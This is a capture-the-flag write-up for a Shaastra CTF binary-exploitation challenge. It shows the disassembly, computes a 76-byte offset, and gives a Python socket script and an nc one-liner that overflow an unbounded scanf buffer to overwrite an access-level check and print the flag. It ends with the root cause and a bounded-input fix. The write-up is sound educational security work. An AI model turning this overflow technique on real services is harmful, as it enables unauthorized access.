# pwn/ERROR 404! — Shaastra CTF (125 points)

## Challenge

The service prompts for a username and prints `Error 404 !` unless the process has administrator access. The challenge provides an ELF binary named `err` and exposes the service at:

```text
nc 34.100.195.217 5001
```

The objective is to bypass the access-level check and make the program print `flag.txt`.

## Flag

```text
Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}
```

The flag was obtained from the live service's response after sending the overflow payload; it was not inferred or guessed.

## 1. Binary reconnaissance

The supplied `err` file was identified as a 64-bit x86-64 Linux ELF. It contains symbols and debug information and is not stripped. The binary strings and disassembly reveal the relevant function, `vuln`, and the following important properties:

- The binary was built with `-fno-stack-protector`, so there is no stack-canary check to stop this overwrite.
- The function reads the username using `scanf("%s", buffer)`. The `%s` conversion has no field-width limit, so the input is not bounded to the size of `buffer`.
- The function compares a local integer named `access_level` against `0x539` before opening `flag.txt`.

The important part of the disassembly is:

```asm
401219:  c7 45 fc 00 00 00 00    mov DWORD PTR [rbp-0x4],0x0
...
401243:  48 8d 45 b0             lea rax,[rbp-0x50]
...
401254:  b8 00 00 00 00          mov eax,0x0
401259:  e8 82 fe ff ff          call __isoc23_scanf@plt
40125e:  81 7d fc 39 05 00 00    cmp DWORD PTR [rbp-0x4],0x539
401265:  75 79                   jne 4012e0
```

This establishes the relevant stack locations:

```c
int access_level = 0;       // [rbp-0x4]
char buffer[72];            // input begins at [rbp-0x50]
scanf("%s", buffer);       // unbounded %s conversion

if (access_level == 0x539) {
    // open flag.txt and print its contents
} else {
    puts("Error 404 !");
}
```

The success branch opens `flag.txt`, reads its contents with `fgets`, and prints them using the format string `y0u'v3 g0t 1t ! Fl@g: %s`.

## 2. Calculating the overwrite offset

The input starts at `rbp-0x50`, and the integer checked by the program is stored at `rbp-0x4`. Therefore, the distance from the beginning of the input to `access_level` is:

```text
(rbp - 0x4) - (rbp - 0x50)
= 0x50 - 0x04
= 0x4c
= 76 bytes
```

So the first 76 input bytes reach the start of `access_level`; the next four bytes overwrite the integer itself.

The source-level declaration is a 72-byte array, but the required overwrite offset is **76 bytes** because the compiler's stack layout includes four bytes of padding between the end of the declared array and `access_level`. The disassembly of the supplied binary is authoritative for this offset.

## 3. Constructing the payload

The comparison requires:

```text
access_level == 0x539
```

`0x539` is decimal `1337`. On x86-64, this 32-bit integer is stored in little-endian byte order:

```text
0x00000539  ->  39 05 00 00
```

The payload is therefore:

| Part | Bytes | Purpose |
|---|---:|---|
| Padding | 76 × `A` | Reach `access_level` |
| Replacement integer | `\x39\x05\x00\x00` | Set `access_level` to `0x539` (1337) |
| Terminator | newline | End the `%s` input token |

In Python bytes notation:

```python
payload = b"A" * 76 + (0x539).to_bytes(4, "little") + b"\n"
```

`scanf("%s", ...)` stops at whitespace. The padding bytes and the four bytes representing `0x539` are not whitespace, so they are consumed as input. The newline terminates the token.

## 4. Exploit

### Option A: connect directly with Python

This version sends the payload as raw bytes, which safely preserves the embedded `0x00` bytes in the integer representation:

```python
import socket

HOST = "34.100.195.217"
PORT = 5001

payload = b"A" * 76 + (0x539).to_bytes(4, "little") + b"\n"

with socket.create_connection((HOST, PORT), timeout=10) as sock:
    sock.settimeout(3)

    # Read the service prompt.
    try:
        banner = sock.recv(4096)
        print(banner.decode("utf-8", errors="replace"), end="")
    except socket.timeout:
        pass

    # Send the overwrite.
    sock.sendall(payload)

    # Collect the response. The service may close the connection or
    # leave it open briefly, so a timeout also ends the read loop.
    response = bytearray()
    while True:
        try:
            chunk = sock.recv(4096)
            if not chunk:
                break
            response.extend(chunk)
        except socket.timeout:
            break

    print(response.decode("utf-8", errors="replace"), end="")
```

### Option B: use `nc` from macOS

Run this in the terminal:

```bash
python3 -c 'import sys; sys.stdout.buffer.write(b"A"*76 + (0x539).to_bytes(4, "little") + b"\n")' | nc 34.100.195.217 5001
```

Using `sys.stdout.buffer.write` is preferable to text-oriented output because it sends the payload as bytes, including the two embedded NUL bytes.

## 5. Result from the live service

The service first displayed its prompt:

```text
Enter your username:
```

After receiving the payload, it returned:

```text
y0u'v3 g0t 1t ! Fl@g: Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}
```

This confirms that the overwrite changed `access_level` to `0x539`, causing execution to enter the branch that opens and prints `flag.txt`.

## 6. Why the exploit works

This is a **stack-based buffer overflow used to overwrite an adjacent local variable**. It is not a return-address overwrite and does not require ROP, a leaked address, or control-flow hijacking.

The vulnerable `%s` conversion accepts more non-whitespace input than the 72-byte destination can hold. By placing 76 padding bytes before the replacement integer, the input reaches the local `access_level` variable. Writing `39 05 00 00` at that location makes the program's comparison succeed. The application then follows its intended success path and prints the secret file.

The `%s` conversion also appends its own terminating NUL byte after the input token. In this layout, that byte reaches the saved-frame-pointer area immediately after the overwritten integer. The recorded live execution nevertheless returned the flag successfully; the exploit does not need to overwrite the saved return address to reach the flag-printing branch.

## 7. Local testing note

The provided ELF imports `__isoc23_scanf` with a `GLIBC_2.38` requirement. The analysis environment used during investigation had glibc 2.36, so the original binary could not be executed there directly. Static inspection of the supplied ELF was still possible and gave the exact input and target-variable addresses used to calculate the 76-byte offset.

A separately compiled equivalent test program placed its input buffer at a different stack offset (92 bytes to the target integer). That result was specific to the locally compiled test binary and was **not** used as the exploit offset for the challenge binary. The final 76-byte offset came from the supplied challenge binary's disassembly, and the payload was then confirmed against the live service.

## 8. Root cause and mitigation

The root cause is the unbounded use of `%s` with a fixed-size stack buffer. The program trusts user input to fit in the destination, allowing the input to overwrite nearby stack variables.

A minimal safer approach is to bound the input length. For a 72-byte buffer, a width of 71 leaves room for the terminating NUL byte:

```c
char buffer[72];
if (scanf("%71s", buffer) != 1) {
    // Handle invalid or missing input.
}
```

In production code, input validation should also be separated from authorization. An access level should not be a writable local variable adjacent to an unchecked input buffer; authorization should be derived from a trusted authentication mechanism.

---

**Final flag:** `Shaastra{th3_c4k3_w4s_4_l13_but_th3_0v3rfl0w_w4s_r34l}`
